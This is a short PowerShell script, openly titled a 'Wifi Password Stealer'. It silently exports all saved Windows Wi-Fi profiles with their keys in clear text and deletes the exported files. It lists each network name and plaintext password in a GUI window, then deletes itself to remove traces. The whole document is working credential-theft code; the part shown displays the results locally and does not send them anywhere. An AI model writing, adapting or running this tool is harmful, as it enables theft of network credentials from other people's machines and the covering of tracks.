# --- BLOOD BROWSER: WIFI PASSWORD STEALER ---
Add-Type -AssemblyName System.Windows.Forms

# 1. SILENT EXTRACTION
netsh wlan export profile folder="$env:TEMP" key=clear | Out-Null
$wifiList = @(Get-ChildItem "$env:TEMP\*.xml" | ForEach-Object {
    try {
        [xml]$x = Get-Content $_.FullName
        Remove-Item $_.FullName -Force
        [PSCustomObject]@{
            SSID = $x.WLANProfile.name
            Pass = $x.WLANProfile.securitySettings.sharedKey.keyMaterial
        }
    } catch { Remove-Item $_.FullName -Force -ErrorAction SilentlyContinue }
})

# 2. GUI CONSTRUCTION
$form = New-Object System.Windows.Forms.Form
$form.Text = "Blood Browser - Extracted Credentials"
$form.Size = New-Object System.Drawing.Size(450,320)
$form.BackColor = [System.Drawing.Color]::FromArgb(15, 15, 15)

$list = New-Object System.Windows.Forms.ListView
$list.View = "Details"
$list.FullRowSelect = $true
$list.GridLines = $true
$list.Columns.Add("Network Name (SSID)", 200) | Out-Null
$list.Columns.Add("Plaintext Password", 220) | Out-Null
$list.Location = New-Object System.Drawing.Point(10,10)
$list.Size = New-Object System.Drawing.Size(410,220)
$list.BackColor = [System.Drawing.Color]::FromArgb(25, 25, 25)
$list.ForeColor = [System.Drawing.Color]::White

foreach ($w in $wifiList) {
    $item = $list.Items.Add($w.SSID)
    $item.SubItems.Add($w.Pass) | Out-Null
}

$btn = New-Object System.Windows.Forms.Button
$btn.Text = "Confirm & Self-Destruct"
$btn.Location = New-Object System.Drawing.Point(140,250)
$btn.Size = New-Object System.Drawing.Size(150,30)
$btn.BackColor = [System.Drawing.Color]::FromArgb(200, 30, 30)
$btn.ForeColor = [System.Drawing.Color]::White
$btn.Add_Click({ $form.Close() })

$form.Controls.Add($list)
$form.Controls.Add($btn)
$form.ShowDialog()

# 3. SELF-DELETION (CLEANUP)
Remove-Item $MyInvocation.MyCommand.Path -Force